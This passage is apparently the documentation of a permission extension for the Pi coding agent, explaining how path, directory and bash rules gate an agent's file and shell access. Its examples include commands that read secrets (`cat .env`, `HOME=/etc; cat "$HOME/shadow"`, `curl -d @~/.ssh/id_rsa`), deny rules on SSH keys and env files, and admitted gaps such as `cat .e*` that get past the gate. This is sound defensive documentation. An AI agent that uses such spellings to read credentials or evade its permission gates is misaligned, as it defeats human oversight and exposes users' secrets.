A bare token that names nothing (e.g. `status` in `git status`, `build` in `npm run build`) is left alone, so ordinary subcommands and branch names never prompt.
An existing file that matches no `path` rule is likewise left alone — the catch-all `"*"` entry alone does not gate it.

A path embedded in a long option (e.g. `--file=/tmp/patterns` in `grep --file=/tmp/patterns target`) is extracted and gated like any other path token; an option value that is not path-shaped (e.g. `--format=json`) is ignored.

On Windows, where a backslash is a path separator, a backslash-relative bash argument (e.g. `dir\file` in `cat dir\file`) is gated by a `path` rule the same as its forward-slash equivalent (`dir/file`) and the same as the file accessed through the `read` tool.
On other platforms a backslash is a legal filename character, so such a token is not treated as a path.

Four orthogonal layers compose with most-restrictive-wins:

| Layer                   | Question                                | Applies to       |
| ----------------------- | --------------------------------------- | ---------------- |
| `path`                  | Is this specific path pattern allowed?  | All tools + bash |
| `external_directory`    | Is accessing outside CWD ok?            | All tools + bash |
| Per-tool patterns       | Is this path ok for this specific tool? | Individual tools |
| `bash` command patterns | Is this command ok?                     | Bash only        |

**Which surface for "allow this directory"?**
Use `path` to **deny** sensitive files wherever they are (`.env`, `~/.ssh/*`); use `external_directory` to **allow** a directory outside the working tree (a cache, a sibling project).
Because the layers compose with most-restrictive-wins, a `path` allow cannot loosen an `external_directory: ask` boundary — `ask` is more restrictive than `allow`, so the prompt still fires.
Adding `"~/.cargo/registry": "allow"` to the `path` surface therefore does **not** stop the outside-CWD prompt; put the rule on `external_directory` instead (see below).

The same ordering runs the other way at the top of the scale.
`deny` is more restrictive than `ask`, so a `deny` on any layer refuses the call **without prompting**, whichever layer carries the rule.
A `bash: {"find / *": "deny"}` rule therefore suppresses the outside-CWD prompt that `find /` would otherwise raise, and the refusal names the `bash` rule that decided rather than the boundary that asked.

Configs without a `path` key behave identically to before — the gate does not fire.
When no `path` key is present, the universal fallback (`permission["*"]`) applies: `"*": "allow"` keeps the gate transparent, while `"*": "deny"` would deny all file access via every surface including `path`.

> **Ordering matters.**
> Rules use last-match-wins.
> `{ "*.env": "deny", "*": "allow" }` allows `.env` because `"*"` is last and matches everything.
> Put the catch-all first: `{ "*": "allow", "*.env": "deny" }`.

#### `.env` recipe

Deny all env files but allow the example template:

```jsonc
{
  "permission": {
    "path": {
      "*": "allow",
      "*.env": "deny",
      "*.env.*": "deny",
      "*.env.example": "allow"
    }
  }
}
```

This denies `.env`, `.env.local`, `.env.production`, and `src/.env`, but allows `.env.example`.
Bash commands like `cat .env`, `cp .env .env.backup`, and `echo secret > .env` (redirect targets) are all caught.
Other spellings can get through, `cat .e*` among them; see [Known limits](known-limits.md).

#### Composition with per-tool rules

A per-tool allow does not override a `path` deny — the path gate runs first.
Conversely, a per-tool deny still blocks even when the `path` surface allows:

```jsonc
{
  "permission": {
    "path": { "*": "allow" },
    "read": "deny"
  }
}
```

Here `read` calls pass the `path` gate but are blocked by the `read` tool gate.

### `external_directory` Surface

Controls access to paths outside the active working directory.
Use a pattern map to allow specific directories without opening all external access:

```jsonc
{
  "permission": {
    "external_directory": {
      "*": "ask",
      "~/development/*": "allow"
    }
  }
}
```

`external_directory` is evaluated before the normal tool permission check.
For example, `read: "allow"` can permit ordinary reads while `external_directory: "ask"` still requires confirmation before reading `../outside.txt` or an absolute path outside `ctx.cwd`.
Optional-path search tools (`find`, `grep`, `ls`) skip this check when no `path` is provided.

When no `external_directory` key is present, the universal fallback (`permission["*"]`) applies.
So `"*": "allow"` lets every outside-CWD access through with no prompt and, like any policy allow, no review-log entry; the examples on this page set `"*": "ask"` inside `external_directory` so the boundary asks regardless of the fallback.

#### Allow an outside-CWD cache directory

When an agent keeps reading a local cache outside the working tree — `~/.cargo/registry`, `~/.npm`, `~/go/pkg/mod` — and you want to stop confirming it every time, allow that directory on the `external_directory` surface:

```jsonc
{
  "permission": {
    "external_directory": {
      "*": "ask",
      "~/.cargo/registry/*": "allow"
    }
  }
}
```

The trailing `*` is required and it crosses subdirectory boundaries: `*` is a greedy match (not a single path segment), so `~/.cargo/registry/*` allows every file beneath the directory, however deep.
Do not write `~/.cargo/registry/**` — `**` is not a distinct globstar, and a single `*` already recurses.
A bare `~/.cargo/registry` (no `*`) matches only the directory entry itself, not the files inside it, which is the usual reason a hand-written allow rule appears to do nothing.
The pattern is stored and displayed as written (`~/.cargo/registry/*`) in logs and approval dialogs.

For caches you only ever **read**, `piInfrastructureReadPaths` is a lighter alternative — it auto-allows read-only tools (`read`, `find`, `grep`, `ls`) and bypasses the gate entirely, but it does not cover `write`/`edit` or bash.
Use `external_directory` when the allowance must apply to every tool.

Bash commands are covered on a best-effort basis: the extension parses the command and applies the same gate to each path it can read there that resolves outside `ctx.cwd`.
That catches ordinary mistakes and is not a boundary; [Known limits](known-limits.md) lists what gets through.
Quoting is understood, so `ls "$HOME/x"` and `ls $HOME/x` are treated alike, and so are `ls "$HOME"` and `ls $HOME`.

What the bash projection resolves:

- Absolute, home-relative (`~/`), parent-traversal (`../`), and separator-bearing tokens, plus redirect targets (`> out.txt`, including a file the redirect creates) and values embedded in long options (`--file=/tmp/patterns`).
- The plain shell variables `$HOME` / `${HOME}` and `$PWD` / `${PWD}`, as a whole argument or at the start of one, so `$HOME/x` is gated exactly as `~/x` and the literal absolute spelling, whether or not the target exists, as long as the command does not reassign them.
- Relative tokens, against the working directory produced by folding current-shell `cd` commands whose target is literal or names the home directory: `cd ~`, `cd ~/x`, `cd $HOME`, `cd "$HOME/x"`, or a bare `cd`.
  The options `-L`, `-P`, and `-e` ahead of the target are read, so `cd -P /etc` moves to `/etc`.
  A `cd` inside `if` or a loop is not followed ([known limit](known-limits.md#paths-that-lead-somewhere-else)).
- A bare token (`cat id_rsa`) when it names an existing filesystem entry.

What it deliberately does not resolve: any other variable (`$CONFIG_DIR`), a command substitution (`$(cmd)`), an expansion carrying an operator (`${HOME:-/tmp}`), a variable reached through an assignment (`CURRENT="$HOME"; ls "$CURRENT"`), and `$HOME`, `$PWD`, or a leading `~` in a command that reassigns the variable anywhere (`HOME=/etc; cat "$HOME/shadow"`), including through `read`, `unset`, `eval`, or `source`.
A non-literal `cd` (`cd "$DIR"`) makes the working directory unknown, after which relative tokens are kept literal rather than resolved against a guess.
So does a `cd` to another user's home (`~user`), to `~+`, `~-`, `-`, or `$PWD`, to a home path holding an escape, glob, or brace (`cd ~/my\ dir`), or to any home spelling in a command that visibly reassigns `HOME`.
Quote the part that needs it to keep the directory known: `cd ~/"my dir"`.
A `cd` with any option other than `-L`, `-P`, and `-e` (`cd -@ x`) also makes it unknown; after `--`, a name such as `-x` is a directory.
A `cd` is taken to run and succeed, so after one that fails or is skipped (`true || cd ~/x; cat ../y`), relative tokens are resolved against the directory it named rather than the one the shell stayed in.
A `HOME` reassigned through a wrapper (`command export HOME=…`) is not noticed, so a later `~` is still read as the original home directory.
Commands whose payload is opaque (`bash -c`, `eval`, `sudo`, `xargs`) are floored to `ask` instead of projected.
None of this is a guarantee, and it is not being extended: [ADR 0017](https://github.com/gotgenes/pi-packages/blob/main/packages/pi-permission-system/docs/decisions/0017-bash-path-reading-is-best-effort.md) says which gaps are still fixed.

(The separate `bash` command-pattern surface does evaluate commands nested inside substitutions and subshells; see that section.) OS device paths (`/dev/null`, `/dev/stdin`, `/dev/stdout`, `/dev/stderr`) are always excluded.

#### Symlinked paths

A `path`, `external_directory`, or per-tool file-pattern rule (`read`/`write`/`edit`/`grep`/`find`/`ls`) matches the path **as the agent references it** (for a built-in file tool, the file Pi opens) and the OS-resolved (symlink-followed) path.
This matters on macOS, where `/tmp` is a symlink to `/private/tmp`: a rule keyed on `/tmp/*` allows access via `/tmp` even though the access resolves to `/private/tmp`, and a rule keyed on `/private/tmp/*` works too.

```jsonc
{
  "permission": {
    "external_directory": {
      "*": "ask",
      "/tmp/*": "allow"
    }
  }
}
```

The same dual-form matching protects the `path` surface and the per-tool file patterns: a `path` (or `read`/`write`/`edit`/`grep`/`find`/`ls`) deny on `~/.ssh/*` or `*.env` also catches a symlink whose resolved target matches the pattern, so an aliasing symlink does not get past it.
For `external_directory`, the decision of whether a path is outside the working directory always uses the resolved form, so a symlink inside it that points outside still fires the gate; only which allow/deny/ask pattern matches considers both forms.

A `..` in the path is resolved first, in the text, for absolute and relative paths alike.
Under the policy above, `cat /tmp/../etc/passwd` asks, because it is matched as `/etc/passwd`; likewise an allow on `src/*` does not cover `src/../secrets/x`.
A leading `..` has nothing before it to resolve, so it stays, and a rule on `../sibling/*` matches `../sibling/x`.
A rule that names `..` after a directory (`"*/../*": "deny"`) therefore does not match `src/../x` on these surfaces; to refuse the spelling itself, write a [`bash` rule](#bash-surface), which matches the command's text.
In a bash command, a path that can only be matched as typed keeps its `..`:

- on the `path` surface, a relative path whose working directory is unknown, for example after a `cd` whose target cannot be resolved or in a part of the command the parser had to recover;
- on the `path` and `external_directory` surfaces, a [POSIX absolute path on Windows](#git-bash--msys-paths-on-windows).

On macOS and Linux the resolved form is also the spelling the filesystem stores.
On a case-insensitive, normalization-insensitive volume (APFS, the macOS default), `secret.md` opens `Secret.md` and an NFC-spelled `café.txt` opens an NFD-stored name, so a rule keyed on the on-disk spelling (`~/notes/Secret.md`) matches each such variant, and a case variant of a path inside the working directory counts as inside it.
Key a path rule on the spelling `ls` shows: a rule in any other spelling matches only that spelling, typed exactly, so a deny on `~/notes/secret.md` misses `SECRET.MD`.

#### Pi Infrastructure Read Auto-Allow

Read-only tools (`read`, `find`, `grep`, `ls`) targeting Pi infrastructure paths are automatically allowed without triggering the gate, even when `external_directory` is `ask` or a catch-all `deny`.
Infrastructure paths include:

1. Pi's harness entries under the agent config directory (`~/.pi/agent/` or `$PI_CODING_AGENT_DIR`): the directories `agents/`, `extensions/`, `git/`, `npm/`, `prompts/`, `skills/`, and `themes/`, and the files `settings.json`, `SYSTEM.md`, `APPEND_SYSTEM.md`, and `AGENTS.md`
2. The global `node_modules` root (auto-discovered from the extension's own install path; falls back to `npm root -g` when running from a local development checkout)
3. Pi's own install directory (auto-discovered via the coding-agent `getPackageDir()` API, so Pi's bundled docs and examples are readable regardless of install layout)
4. Project-local Pi packages (`<cwd>/.pi/npm/` and `<cwd>/.pi/git/`)
5. Any paths listed in `piInfrastructureReadPaths`

Everything else under the agent config directory, such as `auth.json`, `models.json`, `mcp-oauth/`, and `sessions/`, goes through the gate like any other outside path.
This package's own logs directory (`extensions/pi-permission-system/logs/`) is never auto-allowed, even when a `piInfrastructureReadPaths` entry covers it.

A deny rule on `external_directory` or `external_directory_read` whose pattern names an infrastructure path outranks the auto-allow and blocks the read.
A catch-all `"*"` deny and the universal `permission["*"]` fallback do not, so this gate leaves infrastructure reads alone under a deny-by-default policy.
The other gates still apply: a skill's files also answer to its [`skill` rule](#skill-surface).
Rules are last-match-wins, so write the catch-all before the targeted deny.
See [the migration guide](migration/0955-pi-infrastructure-read-narrowed.md) for the change from earlier releases.

Write tools (`write`, `edit`) to infrastructure paths are **not** auto-allowed and still go through the gate.

On Windows, path matching for `external_directory`, `path`, and the path-bearing tools is case-insensitive and tolerant of either separator (`\` or `/`), matching the case-insensitive filesystem.
The separator folding applies to the rule pattern **and** to the value it is matched against, so either side may be written with either separator.
A mixed-case allow override such as `~/AppData/Roaming/npm/node_modules/@earendil-works/pi-coding-agent/*` therefore matches a lowercased, backslash-normalized path value, and a forward-slash rule such as `"/dev/null"` matches a value that is also spelled with forward slashes.
POSIX matching remains case-sensitive and does not fold separators; a case variant of an existing file is matched through its on-disk spelling instead (see Symlinked paths above).

#### Git Bash / MSYS paths on Windows

On Windows, Pi executes bash commands through Git Bash, so a bash token that looks like a POSIX absolute path carries MSYS mount semantics rather than native `node:path.win32` semantics.
The `external_directory` and `path` gates interpret bash tokens accordingly (tool-input paths for `read`/`write`/`edit` keep native Windows semantics, since those tools resolve them through Node's filesystem):

- The safe device paths (`/dev/null`, `/dev/stdin`, `/dev/stdout`, `/dev/stderr`) are recognized as MSYS devices rather than filesystem paths, so they never trigger the `external_directory` gate — the same exclusion that holds on POSIX.
  The cross-cutting `path` surface still governs them on both platforms: if a `path` rule matches the token, it decides.
  A device is therefore allow-listed the way any other path is, written as typed — `path: { "/dev/null": "allow" }`.
- MSYS drive mounts (`/c/…`, `/d/…`) are translated to their Windows equivalent (`C:\…`), so a project file referenced through a mount is matched against its real Windows path and an in-CWD mount is not flagged.
- Every other POSIX-absolute token (`/tmp/foo`, `/usr/bin`) has an install-dependent target this extension cannot resolve deterministically (Git Bash mounts `/tmp` to `%TEMP%`, MSYS2 to its own root), so it is treated as an external path matched and displayed exactly as typed, never rewritten to `C:\tmp\foo`.

To allow-list such a path, write the rule using the path as typed — for example `external_directory: { "/tmp/*": "allow" }` — and the Windows separator folding above makes the forward-slash rule match the Git Bash token.

### Directional Path Surfaces

The `path` and `external_directory` surfaces each carry a **direction**, so a policy can permit reading somewhere without permitting writing there.
Four keys express it:

| Key                        | Governs                                                      |
| -------------------------- | ------------------------------------------------------------ |
| `path_read`                | Reading a file, by path pattern, across all path-aware tools |
| `path_write`               | Writing a file, by path pattern, across all path-aware tools |
| `external_directory_read`  | Reading a path outside the working directory                 |
| `external_directory_write` | Writing to a path outside the working directory              |

The two directions are **independent**, not tiers.
An `allow` on `path_write` does not grant reading, and a `deny` on `path_read` does not restrict writing.
Each direction is decided on its own surface and composed with the others by the usual most-restrictive-wins rule.

#### Bare `path` and `external_directory` are sugar

A bare key expands at load into both of its directional keys.
These two configs mean exactly the same thing:

```jsonc
{ "permission": { "path": { "*": "ask", "~/.ssh/*": "deny" } } }
```

```jsonc
{
  "permission": {
    "path_read": { "*": "ask", "~/.ssh/*": "deny" },
    "path_write": { "*": "ask", "~/.ssh/*": "deny" }
  }
}
```

So every config written before this feature existed keeps its exact meaning, and nothing prompts differently on upgrade.
Bare `path` remains valid and idiomatic indefinitely — it is the right spelling whenever direction does not matter, which is most of the time.

When a bare key and a directional key are both present, the **sugar-derived entries come first and the explicit directional entries append after them**, whatever order the keys appear in the file.
Since rules are last-match-wins, the explicit entry always has the final say, and a config and its key-order-swapped twin mean the same thing.

#### Which direction is a given access?

A tool's identity establishes its direction, and on the bash surface a redirect operator or a known read-only command word can establish it too:

| Access                                                                               | Consults                  |
| ------------------------------------------------------------------------------------ | ------------------------- |
| `read`, `grep`, `find`, `ls`                                                         | the `_read` surface only  |
| `write`                                                                              | the `_write` surface only |
| `edit`                                                                               | both, most-restrictive    |
| An MCP tool or extension tool                                                        | both, most-restrictive    |
| A bash output redirect destination (`>`, `>>`, `>\|`, `&>`)                          | the `_write` surface only |
| A bash input redirect destination (`<`, `<<<`)                                       | the `_read` surface only  |
| An argument of a [pure-reader core](#the-pure-reader-command-core) command           | the `_read` surface only  |
| An argument of a command you [declared](#declaring-your-own-commands-commandeffects) | what you declared         |
| Any other bash path token                                                            | both, most-restrictive    |

An access whose direction cannot be established consults **both** surfaces and takes the more restrictive answer.
That is deliberate: an unproven access is never treated as the narrower one.

A redirect's target reaches its surface whether or not the file exists yet, so a `path_write` pattern governs what a command may create through `>`, not only what it may overwrite.
Only the redirect's literal target counts: a computed one (`> "$OUT"`) is not resolved, as for any other computed path.

A redirect the parser could not make sense of is unproven for the same reason.
The read-write open `<>` is the clearest case: `tree-sitter-bash` has no node for it, so neither half of the operator can be trusted to describe the whole, and its destination consults both surfaces rather than the one the surviving half would name.
The rule is about the parse rather than about `<>`, so it also covers a redirect that is itself well-formed but sits beside something the parser could not read: in `cat $(( > out.txt`, the `> out.txt` consults both surfaces too.
That is deliberate — a command nobody could parse is the last place to assume a file is only being read — and it does not reach past the neighbour, so a redirect in a later statement keeps its proof.

Attribution is per **token**, not per command, so one invocation can do both: in `cat notes.md > /backup/notes.md`, `notes.md` is a read and `/backup/notes.md` is a write.
A redirect operator's proof is absolute — it overrides whatever the command in front of it proved, because `> out.txt` writes `out.txt` however read-only that command is.
When the same path is reached twice with disagreeing directions (`cat a.txt > a.txt`), the two fold to unproven, which consults both surfaces.

When a bash command asks on a path surface, the prompt says why, on a `why` line naming the path that decided the ask, its direction, and what established it: a redirect, the pure-reader core, your global or project `commandEffects`, an option that withdrew the claim, or nothing at all.
For an unproven path it adds that declaring the command in [`commandEffects`](#declaring-your-own-commands-commandeffects) would classify it.
The review log records the same facts on every entry for that ask as `decidingPath`, `effect`, and `effectSource`.
Only the deciding path is recorded, not every path the command referenced; an ask from a file tool (`read`, `write`, `edit`, or an MCP or extension tool) carries none of these, since the tool itself is what establishes its direction.

#### The pure-reader command core

A small, frozen set of command words is read-only for any arguments, in any implementation.
A path token owned by one of them consults the `_read` surface alone:

<!-- BEGIN PURE_READER_CORE -->

`:`, `awk`, `basename`, `cat`, `cd`, `diff`, `dirname`, `echo`, `egrep`, `false`, `fd`, `fgrep`, `find`, `grep`, `head`, `ls`, `pwd`, `realpath`, `rg`, `sed`, `sort`, `stat`, `tail`, `true`, `wc`, `which`

<!-- END PURE_READER_CORE -->

The bar for admission is structural, not popularity: implementation-independent read-only-ness across GNU and BSD alike, no option that redirects output to a file, and effects that do not depend on argument content.
`uniq`, `tee`, `dd`, and `split` each have a positional or option that writes a file; `file` is excluded because `-C`/`--compile` writes a `magic.mgc` file; `less` and `more` can escape to a shell; `git`, `pnpm`, and `node` are subcommand-dependent; `gawk` and `nawk` are not admitted.

Three members are read-only **until an argument says otherwise**, and naming one of these options withdraws the claim — the token falls back to consulting both surfaces:

| Command | Withdrawn by                                                                                |
| ------- | ------------------------------------------------------------------------------------------- |
| `find`  | `-exec`, `-execdir`, `-ok`, `-okdir`, `-delete`, `-fprint`, `-fprint0`, `-fprintf`, `-fls`  |
| `fd`    | `-x`, `-X`, `--exec`, `--exec-batch`                                                        |
| `sort`  | `-o`, `--output`                                                                            |

A long option is matched by any unambiguous abbreviation too (`sort --out=…` withdraws the claim exactly as `--output` does), and a short letter is matched anywhere in a cluster (`-uo`) or with its value attached (`-o/tmp/x`).

An argument whose value only the shell decides withdraws the claim too when it may arrive beginning with `-`, since it could spell any of these options: `$opt`, `"$dir"`, `$(cmd)`, and a leading glob such as `*` all do.
One whose first character is a literal other than `-` cannot become an option unless it can split into several words, so `find packages/*/docs` and `find . \( -name a \)` still read.
A variable can split even inside double quotes (`"x$@"` yields one word per positional parameter, and any variable may be a name reference to an array), so `find /src -name "x$y"` withdraws the claim too.

A core word counts only as a **bare basename**.
`./grep`, `/usr/bin/grep`, and `bin\grep` name programs this audit never saw, so they prove nothing and consult both surfaces.

The core cannot be extended or removed from configuration.
If you do not trust a member of it, deny or ask on the paths themselves — an effect proof only chooses which surface answers, and never overrides the answer.

##### `sed` and `awk`

`sed` and `awk` can write through their script or program as well as their options (`sed 'w out'`, `awk '{print > FILENAME}'`), so a withdrawing option is not enough to guard them.
They are read-only only when the whole command line is **proven** read-only, and anything the proof does not recognize withdraws the claim:

| Command | Proven read-only when                                                                                                                                                                                                                                                            |
| ------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `sed`   | every option is one of `-n`, `-E`, `-r`, `-s`, `-u`, `-z` (clustered or not), `-e`/`--expression`, `--quiet`, `--silent`, `--regexp-extended`, `--separate`, `--unbuffered`, `--null-data`, `--posix`, `--debug`, and `--sandbox`, and every script uses only read-only commands |
| `awk`   | the only options are `-F` and `-v`, and the program text holds no `>`, `\|`, `system`, or `@`                                                                                                                                                                                    |

So `sed -n '1,80p' file`, `sed 's/a/b/g' file`, and `awk '{print $1}' file` read, while `sed -i …`, `sed -f script.sed …`, a script with a `w`, `r`, `e`, `a`, `i`, or `c` command, `s///w` or `s///e`, `awk -f prog.awk …`, and `awk '{print > "out"}' …` consult both surfaces.
A long option is matched only when spelled in full, so every abbreviation (`--in`, `--qui`) withdraws the claim.
`awk`'s check is a character scan rather than a parse, so a comparison such as `NR>=100` withdraws it too.

Two more shapes withdraw the claim:

- An argument whose value only the shell decides (`"$range"`, `$f`, `$(cmd)`, `-*`, `-\i`, `{-i,-n}`), wherever it sits, because it could arrive as `-i` or as the script itself.
- A `sed` script where GNU and BSD would read different commands: a delimiter inside a bracket expression (`s/[/]/x/`), or an `-e` after the first positional.

#### Declaring your own commands: `commandEffects`

The core stays small on purpose, so most of the readers you use every day (`git log`, `git diff`, `strings`) are outside it, and their path arguments consult both surfaces.
`commandEffects` lets you say what your own commands do:

```jsonc
{
  "commandEffects": {
    "git": {
      "unlessOption": ["--output"],
      "subcommands": {
        "log": "read",
        "show": "read",
        "status": "read",
        "diff": "read",
        "remote": { "subcommands": { "show": "read" } }
      }
    },
    "officecli": { "effects": [] }
  }
}
```

A declaration only chooses which surface answers for the paths a command names, exactly as a core word does.
It pays off once a read grant exists for it to reach, which is the recipe to put beside it:

```jsonc
{
  "permission": {
    "external_directory_read": { "*": "allow" },
    "external_directory_write": { "*": "ask" }
  }
}
```

With both, `git log ~/other/repo/file` reads without a prompt, and `git push`, which nobody declared, still asks.

Each key is a command's **bare basename**, and each entry has up to three fields:

| Field          | Meaning                                                                                                                                          |
| -------------- | ------------------------------------------------------------------------------------------------------------------------------------------------ |
| `effects`      | `"read"`, `"write"`, or an array of them. `[]` says the command's arguments touch no file at all.                                                |
| `unlessOption` | Options that withdraw the declaration when they appear anywhere in the command, so its paths consult both surfaces again.                        |
| `subcommands`  | Entries for the word that follows, keyed by that exact word. A value is a nested entry or, as a shorthand, just its `effects` (`"log": "read"`). |

The `effects` and `unlessOption` arrays each accept at most 1,000 entries; a longer list rejects the whole config file.

The rules are fail-closed wherever a rule had to choose:

- **Undeclared is unknown.**
  A command with no entry, a subcommand with no entry, and an entry with no `effects` all consult both surfaces.
- **Subcommands match exactly, as the next word.**
  `git -C ~/other log` and `git --no-pager log` are not `git log`: when an entry declares subcommands and the word in that position is an option or a computed word (`git $SUB`), the subcommand that will run cannot be told, so its paths consult both surfaces.
- **A path-qualified command is a different program.**
  `./git log` and `/usr/bin/git log` match no declaration.
- **An `unlessOption` stem withdraws the declaration, and never substitutes another.**
  It is matched the way the core's own withdrawing options are: a single letter after one dash (`-o`) anywhere in a cluster or with its value attached (`-so`, `-ofile`), a long option (`--output`) bare, with `=value`, or abbreviated (`--out`), and a longer single-dash option (`-exec`) as written or with a suffix (`-execdir`).
  A word whose value only the shell decides withdraws it too when it may arrive beginning with `-`.
  Stems met on the way down to a subcommand all apply to it, which is why the recipe guards `--output` on `git` itself: `git log`, `git show`, and `git diff` all accept `--output=<file>`, which writes it.
- **`["read", "write"]` consults both surfaces**, as an unproven path does; `"write"` alone consults only `_write`, which mostly makes a prompt more honest.

`effects: []` is for a tool whose arguments look like paths and are not.
`officecli set data.xlsx /Sheet1/B1` names a cell, but `/Sheet1/B1` is shaped exactly like `/etc/passwd`, and no rule can tell them apart.
Declaring `officecli` with no effects withdraws its arguments from `path` and `external_directory` entirely, so a `path` deny no longer reaches them either: that is the claim you are making about your own tool.
The `bash` surface still governs the command, including a `bash` rule written against the absolute spelling of one of its arguments.
It is the strongest claim the key can make, so make it only for a tool none of whose options reads or writes a file: `curl` looks like a candidate, but `curl -d @~/.ssh/id_rsa` reads the file it names and `curl -o` writes one.
A redirect on the command (`officecli … > ~/out.xlsx`) and a command nested inside it (`officecli $(cat ~/list)`) keep their own directions.

Three things a declaration cannot do:

- **Override the core.**
  The [pure-reader core](#the-pure-reader-command-core) answers first, including when one of its own guards withdraws a claim, so a declaration for `sed`, `sort`, `find`, or `cat` is never read.
  The extension warns about such an entry when it loads the config.
- **Reach through a wrapper.**
  A declaration describes a command's own arguments: `xargs git log ~/x` keeps the [indirection-wrapper floor](#declarations-and-privilege), and `~/x` consults both surfaces there.
  A wrapper's arguments carry the command it runs, so a declaration keyed by a wrapper itself (`xargs`, `sudo`, `env`, `time`, `timeout`, a shell, `eval`, and the rest of the floor's list) is never read either, and the extension warns about it when it loads the config.
  That list is the floor's, not every prefix command: a declaration for `command`, `exec`, `builtin`, `busybox`, or `ionice` is read like any other and describes the arguments that follow it, which are the command it runs, so do not declare one.
- **Come from an agent.**
  Only the global and project config files declare effects; agent frontmatter cannot, since an agent declaring its own tools read-only would be granting itself relief.

Declarations **shallow-merge by command** across global → project, as `shellTools` does: a project entry replaces a colliding command whole and never drops a global one.
An untrusted project's declarations are not loaded.
The review log records which file classified a path, as `effectSource: "declared-global"` or `"declared-project"`.

#### Wrapper transparency

The [indirection-wrapper floor](#fail-closed-behavior) exists because a wrapper hides the command that should be gated.
Three kinds of wrapper unit have no reason to be floored: one running a [pure reader](#a-wrapper-running-a-pure-reader), one that only [modifies how a command runs](#a-wrapper-that-only-modifies-execution), and one that [runs nothing](#a-wrapper-that-runs-nothing).
The first two resolve by the inner command's own `bash` rules, the third by its own, and the review log records which reason applied as `floorExemption`.

##### A wrapper running a pure reader

For this class the hiding is immaterial: a pure-reader command is read-only for **any** arguments, so `xargs grep -l foo` is provably a read even though what `xargs` feeds it is unknowable.
The floor guards unknowability of *scope*, and scope stays the path surfaces' job — for a wrapped command exactly as for a bare one.

Such a unit is therefore **not** floored.
It resolves by the inner command's own `bash` rules instead, and the review log records `floorExemption: "core-reader"` beside the rule that decided, so an allow the floor would once have prompted for is auditable to the reason that let it through.

All five of these must hold, and each is a way the floor's reason could still apply:

1. The unit is an indirection wrapper.
   An `sh -c`/`eval` payload is not one — see below.
2. The command it runs can be established without passing through an inline shell.
   `watch` and `parallel` hand their whole command line to a shell, and `rush` and `rust-parallel` build theirs from a template, so a unit with any of the four as a layer never qualifies: `watch cat x \; rm y` runs `rm`.
3. Every word the wrapper itself takes (an option, its value, an operand, a `NAME=value` word) is written literally.
   The shell splits or expands a computed word before the wrapper runs, so `sudo -u $U cat x` with `U="root rm y"` runs `rm y cat x`; quoting does not exempt it, since `"$@"` can vanish and a quoted variable can name an array.
   A computed word of the command it runs is fine: `sudo -u root cat $X` still qualifies.
4. That command **proves** a read: a bare-basename core word with no option that withdraws the claim.
   So `xargs sort -o /tmp/x` and `xargs find . -delete` stay floored, and so does `xargs ./grep foo`.
5. The enclosing statement provably writes no file through a redirect.
   A destination the parse cannot resolve — `> $OUT`, `> $(mktemp)` — counts against the exemption rather than for it.

So `xargs grep -l foo`, `xargs wc -l`, `xargs sed -n 1p`, `find . -name '*.ts' -exec cat {} +`, and the no-op probe `sudo -n true` stop prompting under a matching `bash` allow, while `xargs rm`, `xargs sed -i`, and `find . -exec sh -c '…' \;` still prompt.

Three things this does **not** change:

- An explicit `deny` or `ask` on the wrapper is never weakened.
  Only a unit whose own text already resolved to `allow` is affected, so `bash: {"xargs *": "ask"}` still asks.
- A `deny` on the inner command reaches the wrapper.
  Under `bash: {"*": "allow", "grep *": "deny"}`, `xargs grep foo` is denied rather than merely prompted; that holds for every wrapper, exempt or not (see [Fail-closed behavior](#fail-closed-behavior)).
- Path gating is untouched.
  The exemption decides the `bash` surface only, and every path token the command projects still goes through `path` and `external_directory` with the direction its command proved.
  Clause 5 is what keeps that from being a weaker promise than it sounds: a redirect destination the parse cannot resolve (`> $OUT`, `> $(mktemp)`) is not projected onto those surfaces either, so the wrapper keeps its floor rather than relying on a gate that would not see the write.

##### A wrapper that only modifies execution

`time`, `timeout`, `nice`, `stdbuf`, and `setsid` change only *how* the same visible command runs: its timing, kill deadline, scheduling, buffering, or session.
Every operand is on the command line, and the wrapper adds no privilege, environment, or argument feed, so the floor's reason does not hold whatever the inner command does.
Such a unit resolves exactly as the command it runs, and the review log records `floorExemption: "execution-modifier"`.

All four of these must hold, and each keeps the decision about the command that really runs:

1. **Every** wrapper layer is one of the five.
   `time sudo rm -rf x` and `sudo time pnpm test` stay floored, as do `nohup` (it may write `nohup.out`) and `flock` (it creates its lock file).
2. Every option on each layer is one that wrapper is known to take, spelled in full, and every option, value, operand, and `NAME=value` word is written literally.
   A word the shell rewrites (`timeout $D …`, `timeout {5,sudo} …`) may become several, one of them a wrapper, so it keeps the floor.
   So `timeout --sig KILL 5 …` (an abbreviation) and `nice -5 …` stay floored, and so do `time`'s file-writing `-o`, `--output`, and `-a`.
   The admitted options are `time -p`/`-l`/`-h`/`-f`; `timeout -s`/`-k`/`-f`/`-p`/`-v` and their long forms; `nice -n`/`--adjustment`; and `stdbuf -i`/`-o`/`-e` and their long forms.
3. The command it runs is not itself a wrapper or an inline shell, so `timeout 5 bash -c '…'` stays floored.
4. The command it runs is named literally.
   `time ( … )` is decided by the commands inside it, each on its own rule, so `time (rm -rf /tmp/x)` reaches an `rm *` deny.
   `time { …; }` stays floored: the parser reads the group as `time`'s arguments, so the commands inside are not yet gated on their own rules.

So under `bash: {"*": "allow", "git push *": "deny"}`, `time pnpm run lint >/tmp/lint.txt 2>&1` is allowed and `timeout 60 git push --force` is denied, exactly as without the wrapper.
No redirect refusal applies here: the redirect destination goes through `path` and `external_directory` as it does for the bare command, and a destination the parse cannot resolve (`> $OUT`) is unprojected for both forms alike.
When a unit qualifies for both exemptions (`time grep foo`), the review log records `core-reader`.

##### A wrapper that runs nothing

Given no command, `env` prints the environment and runs nothing, exactly as `printenv` does.
There is no command for it to hide, so such a unit resolves by its own `bash` rule (`env …`, or the fallback), and the review log records `floorExemption: "no-command"`.
So under `bash: {"*": "allow"}`, `env | rg '^PI_'`, `env -i`, `env -u FOO`, and `env FOO=1` are allowed.

All three of these must hold, and each is a way a command could still run:

1. The unit is `env` itself, not `env` behind another wrapper: `sudo env` and `time env` stay floored.
   No other wrapper qualifies, since bare `xargs` runs `echo` and `sudo` and `doas` are not audited for their bare forms.
2. Every word after `env` is an option `env` is known to take, that option's value, `--` or a lone `-`, or a `NAME=value` assignment after the options.
   A [refused mode](#declarations-and-privilege) keeps the floor even with no command (`env -C /tmp`, `env -S 'rm x'`), and so does a quoted assignment (`env 'FOO=1'`), which reads as a command.
